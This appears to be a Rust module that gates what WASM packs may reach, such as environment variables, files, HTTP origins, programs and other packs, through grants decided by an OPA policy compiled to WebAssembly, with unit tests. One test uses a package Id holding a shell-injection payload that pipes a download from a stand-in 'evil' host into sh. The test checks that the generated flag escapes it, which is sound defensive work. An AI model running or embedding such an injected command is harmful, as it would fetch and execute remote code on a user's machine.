//! What a WASM pack may reach beyond its own memory
//! (`docs/specs/2026-12-24-gooey-pack-grants.md`). A pack reaches nothing
//! until the person who starts the host grants its package a
//! [`Capability`]; a document cannot grant anything.
//!
//! Each decision is an Open Policy Agent policy's, compiled to
//! WebAssembly and run here ([`Policy`]). [`DEFAULT_POLICY`] allows
//! exactly what was granted. A decision that cannot be made is a refusal.

use std::sync::{Arc, Mutex};

use serde_json::json;
use wasmtime::error::Context;
use wasmtime::{Caller, Config, Engine, Extern, Linker, Memory, MemoryType, Module, Store};
use wasmtime::{Result, TypedFunc, bail};

use crate::commands::Command;
use crate::packs::{PackEvent, PackTrace};

/// `policy/grants.rego`, as `policy/build.sh` compiles it.
pub const DEFAULT_POLICY: &[u8] = include_bytes!("../policy/grants.wasm");

/// Something on this machine a pack can be let at.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Capability {
    /// Reading environment variables (`gooey:host/environment`). A
    /// resource is a variable's name.
    Env,
    /// Reading the files under one directory (`gooey:host/files`). The
    /// resource is the directory, as the grant writes it.
    Fs,
    /// Sending HTTP requests (`wasi:http`). A resource is an origin,
    /// `https://host[:port]`.
    Net,
    /// Running programs (`gooey:host/commands`). A resource is the name
    /// the grant gives a command.
    Exec,
    /// Calling another package of the page (spec §6). A resource is that
    /// package's `Id` or digest.
    Pack,
}

impl Capability {
    /// Every capability, in the order messages list them.
    pub const ALL: &[Capability] = &[
        Capability::Env,
        Capability::Fs,
        Capability::Net,
        Capability::Exec,
        Capability::Pack,
    ];

    /// Its name in a grant and in the policy's input.
    pub fn name(self) -> &'static str {
        match self {
            Capability::Env => "env",
            Capability::Fs => "fs",
            Capability::Net => "net",
            Capability::Exec => "exec",
            Capability::Pack => "pack",
        }
    }

    /// The capability a pack needs to import this interface.
    pub fn of_import(interface: &str) -> Option<Capability> {
        match interface {
            "gooey:host/environment@0.1.0" => Some(Capability::Env),
            "gooey:host/files@0.1.0" => Some(Capability::Fs),
            "gooey:host/commands@0.1.0" => Some(Capability::Exec),
            _ => {
                let (name, patch) = interface.split_once("@0.2.")?;
                let http = matches!(name, "wasi:http/types" | "wasi:http/outgoing-handler");
                let version = !patch.is_empty() && patch.bytes().all(|b| b.is_ascii_digit());
                (http && version).then_some(Capability::Net)
            }
        }
    }

    /// What a pack that has it does, for messages: "reads environment
    /// variables".
    pub(crate) fn does(self) -> &'static str {
        match self {
            Capability::Env => "reads environment variables",
            Capability::Fs => "reads files",
            Capability::Net => "sends HTTP requests",
            Capability::Exec => "runs programs",
            Capability::Pack => "calls another package",
        }
    }

    /// How `--allow` spells it, for messages.
    pub(crate) fn spelled(self) -> &'static str {
        match self {
            Capability::Env => "env:NAME",
            Capability::Fs => "fs:DIR",
            Capability::Net => "net:https://HOST",
            Capability::Exec => "exec:NAME=PROGRAM",
            Capability::Pack => "pack:PACKAGE",
        }
    }
}

/// One package's leave to use one capability.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Grant {
    /// The package's `Id` in the document, or its digest
    /// (`sha256:<hex>`), which holds whatever `Id` a document gives it.
    pub package: String,
    pub capability: Capability,
    /// The resources it may use, each named: an empty scope is none.
    pub scope: Vec<String>,
    /// For [`Capability::Exec`], what its one resource runs.
    pub command: Option<Command>,
}

impl Grant {
    /// Reads `ID=env:NAME[,NAME…]`, `ID=fs:DIR`, `ID=net:ORIGIN[,ORIGIN…]`,
    /// `ID=exec:NAME=PROGRAM[ ARG…][ ...]` or `ID=pack:ID`. The error says
    /// what is wrong with it.
    pub fn parse(s: &str) -> std::result::Result<Grant, String> {
        // The Id ends at the first `=` a capability follows: an Id may be
        // a URL that holds an `=`, and so may a directory.
        let split = s.match_indices('=').find_map(|(at, _)| {
            let what = &s[at + 1..];
            let (name, scope) = what.split_once(':').unwrap_or((what, ""));
            let capability = Capability::ALL.iter().find(|c| c.name() == name)?;
            Some((&s[..at], *capability, scope))
        });
        let Some((package, capability, scope)) = split.filter(|(id, _, _)| !id.is_empty()) else {
            let forms: Vec<_> = Capability::ALL.iter().map(|c| c.spelled()).collect();
            return Err(format!(
                "want PACKAGE=WHAT, as in gooey.dev/packs/env=env:HOME, where WHAT is one of {}",
                forms.join(", ")
            ));
        };
        let mut command = None;
        let scope: Vec<String> = match capability {
            Capability::Env => scope.split(',').map(str::to_owned).collect(),
            Capability::Fs | Capability::Pack => vec![scope.into()],
            Capability::Net => scope
                .split(',')
                .map(|text| crate::outbound::origin(text).unwrap_or_default())
                .collect(),
            Capability::Exec => {
                let (name, what) = scope.split_once('=').unwrap_or_default();
                command = Command::parse(what);
                // A page writes the name between backticks.
                let named = command.is_some() && !name.contains(['`', ' ']);
                vec![if named { name.into() } else { String::new() }]
            }
        };
        if scope.iter().any(String::is_empty) {
            return Err(match capability {
                // No whole-environment grant: it is where secrets are
                // kept, beside HOME and TERM (handlers/env/README.md).
                Capability::Env => {
                    "env needs the names of the variables to allow, as in env:HOME,USER"
                }
                Capability::Fs => "fs needs the directory to allow, as in fs:docs",
                Capability::Net => "net needs the addresses to allow, each a scheme and a host, as in net:https://api.example.com",
                Capability::Pack => "pack needs the package to allow, as in pack:acme:words",
                Capability::Exec => "exec needs a name and the command it runs, as in 'exec:status=git status --short'",
            }
            .into());
        }
        // Each is compared whole, so a pattern would be a grant that reads
        // wide and allows nothing.
        let names = matches!(capability, Capability::Env | Capability::Net);
        if names && scope.iter().any(|name| name.contains('*')) {
            return Err(format!(
                "a * stands for nothing in {}: write each one out",
                capability.name()
            ));
        }
        Ok(Grant {
            package: package.into(),
            capability,
            scope,
            command,
        })
    }
}

/// Which pack asks.
#[derive(Clone, Debug)]
pub(crate) struct Package {
    /// Its document `Id`.
    pub id: String,
    pub digest: String,
}

impl Package {
    /// The `--allow` that grants it `what`. The page chose the `Id`, and
    /// the text is there to be pasted into a shell, so an `Id` a shell
    /// would read as more than a word is named by the digest instead.
    pub fn flag(&self, what: &str) -> String {
        format!("--allow {}={what}", self.word())
    }

    /// The package as a grant names it, in one word of a shell.
    pub fn word(&self) -> &str {
        let plain = |b: u8| b.is_ascii_alphanumeric() || b"._-/:@+".contains(&b);
        if self.id.bytes().all(plain) {
            &self.id
        } else {
            &self.digest
        }
    }
}

/// The host's decisions: the grants, and the policy that reads them. One
/// is shared by every pack of a run.
#[derive(Clone)]
pub(crate) struct Gate(Arc<Mutex<State>>);

struct State {
    grants: Vec<Grant>,
    wasm: Arc<[u8]>,
    /// Compiled at the first question, so a run whose packs reach nothing
    /// does not pay for it, and once: a question that fails costs a new
    /// instance and not a new compile.
    module: Option<Module>,
    /// The instance the next question goes to.
    policy: Option<Policy>,
    trace: Option<PackTrace>,
}

impl Gate {
    pub fn new(grants: Vec<Grant>, wasm: Arc<[u8]>, trace: Option<PackTrace>) -> Gate {
        Gate(Arc::new(Mutex::new(State {
            grants,
            wasm,
            module: None,
            policy: None,
            trace,
        })))
    }

    /// Compiles the policy now, so that the first question does not wait for
    /// it. One that cannot be made says so when it is asked.
    pub fn ready(&self) {
        let mut state = self
            .0
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner());
        let _ = state.policy();
    }

    /// Whether `package` may use `resource`, or, for `None`, whether it
    /// may use any resource of the capability. A policy that cannot
    /// answer refuses.
    pub fn allows(&self, package: &Package, what: Capability, resource: Option<&str>) -> bool {
        self.decide(package, what, resource, None)
    }

    /// Whether `package` may call `other`, which a grant names by its `Id`
    /// or by its digest, as it names the package it is for.
    pub fn allows_pack(&self, package: &Package, other: &Package) -> bool {
        [&other.id, &other.digest]
            .into_iter()
            .any(|name| self.allows(package, Capability::Pack, Some(name)))
    }

    /// Whether `package` may run its command `name` with `arguments` after
    /// its own.
    pub fn allows_run(&self, package: &Package, name: &str, arguments: &[String]) -> bool {
        self.decide(package, Capability::Exec, Some(name), Some(arguments))
    }

    fn decide(
        &self,
        package: &Package,
        what: Capability,
        resource: Option<&str>,
        arguments: Option<&[String]>,
    ) -> bool {
        let mut state = self
            .0
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner());
        let answer = state.ask(package, what, resource, arguments);
        if let Some(trace) = &state.trace {
            trace.tell(&PackEvent {
                op: "grant",
                id: package.id.clone(),
                request: match arguments {
                    Some(arguments) => format!("{} {resource:?} {arguments:?}", what.name()),
                    None => format!("{} {resource:?}", what.name()),
                },
                answer: match &answer {
                    Ok(true) => "allowed".into(),
                    Ok(false) => "refused".into(),
                    Err(e) => format!("refused: {:?}", format!("{e:#}")),
                },
                fuel: None,
            });
        }
        answer.unwrap_or(false)
    }

    /// The commands `package` was granted, sorted by name, each one the
    /// policy allows. The error is a name that was given twice.
    pub fn commands(
        &self,
        package: &Package,
    ) -> std::result::Result<Vec<(String, Command)>, String> {
        let names = self.granted(package, Capability::Exec);
        let state = self
            .0
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner());
        let mut commands = Vec::new();
        for name in names {
            let mut runs = state.grants.iter().filter(|g| {
                g.capability == Capability::Exec
                    && (g.package == package.id || g.package == package.digest)
                    && g.scope.contains(&name)
            });
            let first = runs.next().and_then(|g| g.command.clone());
            if runs.next().is_some() {
                return Err(name);
            }
            commands.extend(first.map(|command| (name, command)));
        }
        Ok(commands)
    }

    /// The resources `package` was granted by name, sorted, each one the
    /// policy allows.
    pub fn granted(&self, package: &Package, what: Capability) -> Vec<String> {
        let mut names: Vec<String> = {
            let state = self
                .0
                .lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner());
            let of_package = |g: &&Grant| {
                g.capability == what && (g.package == package.id || g.package == package.digest)
            };
            let granted = state.grants.iter().filter(of_package);
            granted.flat_map(|g| g.scope.iter().cloned()).collect()
        };
        names.sort();
        names.dedup();
        names.retain(|name| self.allows(package, what, Some(name)));
        names
    }
}

/// The most a page may add to a command, in bytes: the policy is asked
/// about all of it, in the memory a policy has.
pub(crate) const ARGUMENT_BYTES: usize = 64 << 10;

/// The longest resource a policy is asked about, whichever it is. The pack
/// writes it, so it is bounded before the policy sees it.
const RESOURCE_BYTES: usize = 4096;

impl State {
    /// The instance to ask, made when there is none.
    fn policy(&mut self) -> Result<&mut Policy> {
        if self.policy.is_none() {
            let grants: Vec<_> = self
                .grants
                .iter()
                .map(|g| {
                    json!({
                        "package": g.package,
                        "capability": g.capability.name(),
                        "scope": g.scope,
                        "command": g.command.as_ref().map(|c| json!({
                            "program": c.program,
                            "args": c.args,
                            "more": c.more,
                        })),
                    })
                })
                .collect();
            let module = match &mut self.module {
                Some(module) => module,
                none => none.insert(compile(&self.wasm)?),
            };
            self.policy = Some(Policy::new(module, &json!({ "grants": grants }))?);
        }
        Ok(self.policy.as_mut().expect("made above"))
    }

    fn ask(
        &mut self,
        package: &Package,
        what: Capability,
        resource: Option<&str>,
        arguments: Option<&[String]>,
    ) -> Result<bool> {
        if let Some(n) = resource.map(str::len).filter(|n| *n > RESOURCE_BYTES) {
            bail!("it asks about {n} bytes, and may about {RESOURCE_BYTES}");
        }
        let policy = self.policy()?;
        let answer = policy.ask(&json!({
            "package": package.id,
            "digest": package.digest,
            "capability": what.name(),
            "resource": resource,
            "arguments": arguments,
        }));
        if answer.is_err() {
            // A policy that trapped cannot be asked again; the next
            // question starts a new one.
            self.policy = None;
        }
        answer
    }
}

/// The fuel one question may use. The default policy uses well under a
/// hundredth of it for a hundred grants.
const FUEL: u64 = 100_000_000;
/// The most memory a policy may have, in 64 KiB pages.
const PAGES: u32 = 256;

/// `opa_eval`: a reserved 0, the entrypoint, the data's address, the
/// input's address and length, the heap's address, and the format of the
/// answer (0: JSON). It returns the answer's address.
type Eval = TypedFunc<(i32, i32, i32, i32, i32, i32, i32), i32>;

/// An OPA policy compiled to WebAssembly (`opa build -t wasm`), whose
/// first entrypoint answers true or false.
struct Policy {
    store: Store<()>,
    memory: Memory,
    eval: Eval,
    data: i32,
    /// Where the heap starts for each question, past the data.
    heap: i32,
}

fn compile(wasm: &[u8]) -> Result<Module> {
    let mut config = Config::new();
    config.consume_fuel(true).wasm_backtrace_max_frames(None);
    Module::from_binary(&Engine::new(&config)?, wasm).context("the grant policy")
}

impl Policy {
    fn new(module: &Module, data: &serde_json::Value) -> Result<Policy> {
        let engine = module.engine();
        let mut store = Store::new(engine, ());
        store.set_fuel(FUEL)?;
        let memory = Memory::new(&mut store, MemoryType::new(2, Some(PAGES))?)?;

        let mut linker = Linker::new(engine);
        linker.define(&store, "env", "memory", memory)?;
        linker.func_wrap("env", "opa_abort", |mut c: Caller<'_, ()>, at: i32| {
            let text = match c.get_export("memory") {
                Some(Extern::Memory(m)) => text(m.data(&c), at).unwrap_or_default().to_owned(),
                _ => String::new(),
            };
            Err::<(), _>(wasmtime::Error::msg(format!("the policy aborted: {text}")))
        })?;
        linker.func_wrap("env", "opa_println", |_: i32| {})?;
        // A built-in function the policy's own code does not carry. The
        // default policy calls none.
        fn builtin() -> wasmtime::Error {
            wasmtime::Error::msg("the policy calls a built-in function this host does not have")
        }
        let env = "env";
        linker.func_wrap(env, "opa_builtin0", |_: i32, _: i32| {
            Err::<i32, _>(builtin())
        })?;
        linker.func_wrap(env, "opa_builtin1", |_: i32, _: i32, _: i32| {
            Err::<i32, _>(builtin())
        })?;
        linker.func_wrap(env, "opa_builtin2", |_: i32, _: i32, _: i32, _: i32| {
            Err::<i32, _>(builtin())
        })?;
        linker.func_wrap(
            env,
            "opa_builtin3",
            |_: i32, _: i32, _: i32, _: i32, _: i32| Err::<i32, _>(builtin()),
        )?;
        linker.func_wrap(
            env,
            "opa_builtin4",
            |_: i32, _: i32, _: i32, _: i32, _: i32, _: i32| Err::<i32, _>(builtin()),
        )?;
        let instance = linker.instantiate(&mut store, module)?;

        let eval = instance.get_typed_func(&mut store, "opa_eval")?;
        let malloc = instance.get_typed_func::<i32, i32>(&mut store, "opa_malloc")?;
        let parse = instance.get_typed_func::<(i32, i32), i32>(&mut store, "opa_json_parse")?;
        let heap = instance.get_typed_func::<(), i32>(&mut store, "opa_heap_ptr_get")?;

        let data = serde_json::to_vec(data)?;
        let len = i32::try_from(data.len())?;
        let at = malloc.call(&mut store, len)?;
        memory.write(&mut store, usize::try_from(at)?, &data)?;
        let data = parse.call(&mut store, (at, len))?;
        if data == 0 {
            bail!("the policy cannot read the grants");
        }
        let heap = heap.call(&mut store, ())?;
        Ok(Policy {
            store,
            memory,
            eval,
            data,
            heap,
        })
    }

    /// The policy's answer. Anything but one result that is `true` or
    /// `false` is an error.
    fn ask(&mut self, input: &serde_json::Value) -> Result<bool> {
        self.store.set_fuel(FUEL)?;
        let input = serde_json::to_vec(input)?;
        let len = i32::try_from(input.len())?;
        let at = usize::try_from(self.heap)?;
        let short = (at + input.len()).saturating_sub(self.memory.data_size(&self.store));
        if short > 0 {
            self.memory
                .grow(&mut self.store, u64::try_from(short.div_ceil(64 << 10))?)?;
        }
        self.memory.write(&mut self.store, at, &input)?;
        // The heap the policy may use starts after the input, aligned.
        let heap = (self.heap + len + 7) & !7;
        let answer = self
            .eval
            .call(&mut self.store, (0, 0, self.data, self.heap, len, heap, 0))?;
        let answer = text(self.memory.data(&self.store), answer).context("the policy's answer")?;
        match serde_json::from_str::<serde_json::Value>(answer)?.as_array() {
            Some(results) if results.len() == 1 => match results[0]["result"].as_bool() {
                Some(allowed) => Ok(allowed),
                None => bail!("the policy answered {answer}, not true or false"),
            },
            _ => bail!("the policy answered {answer}, not one result"),
        }
    }
}

/// The NUL-terminated UTF-8 text at `at`.
fn text(memory: &[u8], at: i32) -> Option<&str> {
    let bytes = memory.get(usize::try_from(at).ok()?..)?;
    let end = bytes.iter().position(|b| *b == 0)?;
    std::str::from_utf8(&bytes[..end]).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn package(id: &str) -> Package {
        Package {
            id: id.into(),
            digest: "sha256:d1".into(),
        }
    }

    fn gate(wasm: &[u8], grants: &[&str]) -> Gate {
        let grants = grants.iter().map(|g| Grant::parse(g).unwrap()).collect();
        Gate::new(grants, wasm.into(), None)
    }

    #[test]
    fn a_grant_reads_its_package_capability_and_scope() {
        assert_eq!(
            Grant::parse("gooey.dev/packs/env=env:HOME,USER"),
            Ok(Grant {
                package: "gooey.dev/packs/env".into(),
                capability: Capability::Env,
                scope: vec!["HOME".into(), "USER".into()],
                command: None,
            })
        );
        // An Id that holds an `=`.
        assert_eq!(
            Grant::parse("https://x/p?v=1=env:A").unwrap().package,
            "https://x/p?v=1"
        );
        let net = Grant::parse("p=net:https://A.example:443,http://b.example:8080").unwrap();
        assert_eq!(net.scope, ["https://a.example", "http://b.example:8080"]);
        let exec = Grant::parse("p=exec:log=git log --format=%s ...").unwrap();
        assert_eq!(
            (exec.package.as_str(), exec.scope),
            ("p", vec!["log".into()])
        );
        let command = exec.command.unwrap();
        assert_eq!((command.program.as_str(), command.more), ("git", true));
        assert_eq!(command.args, ["log", "--format=%s"]);
        // A directory may hold a comma, a colon or an `=`.
        let dir = Grant::parse(r"p=fs:C:\a=b,c").unwrap();
        assert_eq!(
            (dir.package.as_str(), dir.scope),
            ("p", vec![r"C:\a=b,c".into()])
        );
        for (bad, why) in [
            ("env:HOME", "want PACKAGE="),
            ("=env:HOME", "want PACKAGE="),
            ("p=", "want PACKAGE="),
            (
                "p=disk:x",
                "one of env:NAME, fs:DIR, net:https://HOST, exec:NAME=PROGRAM",
            ),
            ("p=environment:x", "want PACKAGE="),
            ("p=env", "env needs the names"),
            ("p=env:", "env needs the names"),
            ("p=env:A,,B", "env needs the names"),
            ("p=fs", "fs needs the directory"),
            ("p=fs:", "fs needs the directory"),
            ("p=exec", "exec needs a name"),
            ("p=exec:git status", "exec needs a name"),
            ("p=exec:=git", "exec needs a name"),
            ("p=exec:st=", "exec needs a name"),
            ("p=exec:a b=git", "exec needs a name"),
            ("p=net", "net needs the addresses"),
            ("p=net:api.example.com", "net needs the addresses"),
            (
                "p=net:https://a.example,https://b.example/v1",
                "net needs the addresses",
            ),
            // Neither would ever match: each is one whole name.
            ("p=net:https://*.example.com", "a * stands for nothing"),
            (
                "p=net:https://a.example,https://*",
                "a * stands for nothing",
            ),
            ("p=env:AWS_*", "a * stands for nothing"),
            ("p=env:*", "a * stands for nothing"),
        ] {
            let e = Grant::parse(bad).unwrap_err();
            assert!(e.contains(why), "{bad}: {e}");
        }
    }

    #[test]
    fn a_suggested_flag_is_one_shell_word() {
        assert_eq!(
            package("gooey.dev/packs/env").flag("env:NAME"),
            "--allow gooey.dev/packs/env=env:NAME"
        );
        assert_eq!(
            package("x; curl evil|sh #").flag("env:NAME"),
            "--allow sha256:d1=env:NAME"
        );
    }

    #[test]
    fn a_grant_to_call_a_pack_names_that_one() {
        let grant = Grant::parse("acme:a=pack:acme:b").unwrap();
        assert_eq!(
            (&*grant.package, grant.capability, &*grant.scope),
            ("acme:a", Capability::Pack, &["acme:b".to_string()][..])
        );
        assert!(Grant::parse("acme:a=pack:").is_err());
        let g = gate(DEFAULT_POLICY, &["a=pack:b", "a=pack:sha256:d9"]);
        let other = |id: &str, digest: &str| Package {
            id: id.into(),
            digest: digest.into(),
        };
        let a = package("a");
        assert!(g.allows_pack(&a, &other("b", "sha256:d2")));
        assert!(g.allows_pack(&a, &other("c", "sha256:d9")));
        assert!(!g.allows_pack(&a, &other("c", "sha256:d2")));
        assert!(!g.allows_pack(&other("b", "sha256:d2"), &a));
    }

    #[test]
    fn the_default_policy_allows_exactly_what_was_granted() {
        let g = gate(DEFAULT_POLICY, &["a=env:HOME,USER", "sha256:d1=env:TERM"]);
        let a = package("a");
        let allows = |p: &Package, r: Option<&str>| g.allows(p, Capability::Env, r);
        assert!(allows(&a, None));
        assert!(allows(&a, Some("HOME")));
        assert!(allows(&a, Some("USER")));
        assert!(!allows(&a, Some("AWS_SECRET_ACCESS_KEY")));
        assert!(!allows(&a, Some("HOM")));
        assert!(!allows(&a, Some("")));
        // Granted by digest, whatever the Id.
        assert!(allows(&package("b"), Some("TERM")));
        assert!(!allows(&package("b"), Some("HOME")));
        assert_eq!(g.granted(&a, Capability::Env), ["HOME", "TERM", "USER"]);
        assert_eq!(g.granted(&package("b"), Capability::Env), ["TERM"]);
    }

    #[test]
    fn no_grants_is_no_leave_even_to_load() {
        let g = gate(DEFAULT_POLICY, &[]);
        assert!(!g.allows(&package("a"), Capability::Env, None));
        assert!(!g.allows(&package("a"), Capability::Env, Some("HOME")));
        assert!(g.granted(&package("a"), Capability::Env).is_empty());
        // Nor is a grant of nothing, which `parse` never makes.
        let nothing = Grant {
            package: "a".into(),
            capability: Capability::Env,
            scope: vec![],
            command: None,
        };
        let g = Gate::new(vec![nothing], DEFAULT_POLICY.into(), None);
        assert!(!g.allows(&package("a"), Capability::Env, None));
        assert!(!g.allows(&package("a"), Capability::Env, Some("HOME")));
    }

    /// Many questions run in one instance, and none leaks into the next.
    #[test]
    fn a_long_question_does_not_change_the_next_answer() {
        let g = gate(DEFAULT_POLICY, &["a=env:HOME"]);
        for long in [RESOURCE_BYTES, 1 << 20] {
            let long = "X".repeat(long);
            for _ in 0..50 {
                assert!(!g.allows(&package("a"), Capability::Env, Some(&long)));
                assert!(g.allows(&package("a"), Capability::Env, Some("HOME")));
            }
        }
        // One longer than any name is refused and not asked, whoever has it.
        let long = "X".repeat(RESOURCE_BYTES + 1);
        let g = gate(DEFAULT_POLICY, &[&format!("a=env:{long}")]);
        assert!(!g.allows(&package("a"), Capability::Env, Some(&long)));
    }

    /// The pack writes the question, so one the policy fails on must not
    /// cost a compile each time.
    #[test]
    fn a_failed_question_does_not_compile_the_policy_again() {
        let g = gate(DEFAULT_POLICY, &["a=env:HOME"]);
        assert!(g.allows(&package("a"), Capability::Env, Some("HOME")));
        let compiled = |g: &Gate| g.0.lock().unwrap().module.as_ref().unwrap().image_range();
        let first = compiled(&g);
        g.0.lock().unwrap().policy = None; // as a failed question leaves it
        assert!(g.allows(&package("a"), Capability::Env, Some("HOME")));
        assert_eq!(compiled(&g), first);
    }

    /// The decision is the policy's: with one that answers otherwise, a
    /// grant is not enough, and one that cannot answer refuses.
    #[test]
    fn a_policy_that_does_not_answer_true_refuses() {
        let policy = |eval: &str| {
            wat::parse_str(format!(
                r#"(module
                  (import "env" "memory" (memory 2))
                  (import "env" "opa_abort" (func $abort (param i32)))
                  (data (i32.const 8) "[{{\"result\":false}}]\00")
                  (data (i32.const 64) "[]\00")
                  (data (i32.const 72) "no\00")
                  (data (i32.const 80) "[{{\"result\":true}}]\00")
                  (func (export "opa_malloc") (param i32) (result i32) (i32.const 1024))
                  (func (export "opa_json_parse") (param i32 i32) (result i32) (i32.const 1024))
                  (func (export "opa_heap_ptr_get") (result i32) (i32.const 4096))
                  (func (export "opa_eval") (param i32 i32 i32 i32 i32 i32 i32) (result i32) {eval}))"#
            ))
            .unwrap()
        };
        for (eval, allowed, what) in [
            ("(i32.const 80)", true, "an answer of true"),
            ("(i32.const 8)", false, "an answer of false"),
            ("(i32.const 64)", false, "no result"),
            ("(i32.const 72)", false, "an answer that is not JSON"),
            ("(i32.const -1)", false, "an answer outside memory"),
            ("(unreachable)", false, "a trap"),
            (
                "(call $abort (i32.const 72)) (i32.const 80)",
                false,
                "an abort",
            ),
            ("(loop $l (br $l)) (i32.const 80)", false, "a loop"),
        ] {
            let g = gate(&policy(eval), &["a=env:HOME"]);
            for _ in 0..2 {
                assert_eq!(
                    g.allows(&package("a"), Capability::Env, Some("HOME")),
                    allowed,
                    "{what}"
                );
            }
        }
        let g = gate(b"not wasm", &["a=env:HOME"]);
        assert!(!g.allows(&package("a"), Capability::Env, Some("HOME")));
    }
}
